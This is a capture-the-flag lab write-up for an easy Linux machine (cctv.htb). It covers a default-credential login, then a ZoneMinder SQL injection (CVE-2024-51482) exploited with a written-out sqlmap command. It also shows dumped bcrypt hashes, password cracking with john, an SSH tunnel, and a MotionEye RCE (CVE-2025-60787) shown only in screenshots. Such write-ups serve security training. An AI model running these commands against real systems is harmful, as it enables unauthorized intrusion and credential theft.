# FACTS

#### Difficulty: Easy | OS: Linux

## Information Gathering

First thing we do when approaching a new machine is a port scanning with `nmap` to see what services are exposed:

![nmap](images/nmap.png)

From this scan we see that we have only SSH and a Web Server; we go check the server on port 80:

![web1](images/web1.png)

Navigating through the page, the only interesting thing we find is the `Staff Login` button in the top right corner; after clicking on it a login page is presented to us:

![login](images/login.png)

We successfully login with default credentials `admin:admin`

![web2](images/web2.png)

Navigating through this page we don't find anything except for the version of `ZoneMinder` running which is `v1.37.63`; after some research on the web, we find that it is vulnerable to `CVE-2024-51482`, which allows a SQL injection due to a vulnerable function in the php code.

## Exploitation

After finding a Proof of Concept, we can proceed to interrogate the database. Let's first retrieve the cookie of our web session:

![cookie](images/cookie.png)

Now we can query the database:


```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --dbms=MySQL --cookie="ZMSESSID=g9bvcqruo8htk6nkn0gpoeqecj" --tables -D zm --exclude-sysdbs

<SNIP>
```

After navigating the database, we find these credentials in the `users` table:

```
+------------+--------------------------------------------------------------+
| Username   | Password                                                     |
+------------+--------------------------------------------------------------+
| superadmin | $2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbm |
+------------+--------------------------------------------------------------+

+----------+--------------------------------------------------------------+
| Username | Password                                                     |
+----------+--------------------------------------------------------------+
| mark     | $2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG. |
+----------+--------------------------------------------------------------+
```

## Password cracking

We try to crack these hashes with a wordlist and successfully get mark's password:

```bash
john --format=bcrypt --wordlist=rockyou.txt hashSuperAdmin.txt
john --format=bcrypt --wordlist=rockyou.txt hashMark.txt

<SNIP>
--> mark:opensesame
```

We can now ssh as mark:

```bash
$ ssh mark@cctv.htb
```

## Information Gathering

Now that we have user access to the machine, a new information gathering process begins.

We have several ports listening on localhost:

![ports](images/ports.png)

After looking up at those ports, we find that `MotionEye` is listening on port 8765; we can create a SSH tunnel to access from our attack machine:

```bash
$ ssh -L 8765:localhost:8765 mark@cctv.htb
```

Visiting `http://localhost:8765` we are presented this login page:

![eye](images/eye.png)

In the configuration file of `MotionEye` we find valid credentials:

![conf](images/conf.png)

After logging in, in the dash panel we find the version running, which is `0.43.1b4`:

![motion](images/motion.png)

We find that it is vulnerable to `CVE-2025-60787`, which allows RCE due to a client-side validation bypass.

## Exploitation

After finding a Proof of Concept, we can run the exploit:

![exploit](images/exploit.png)

![root](images/root.png)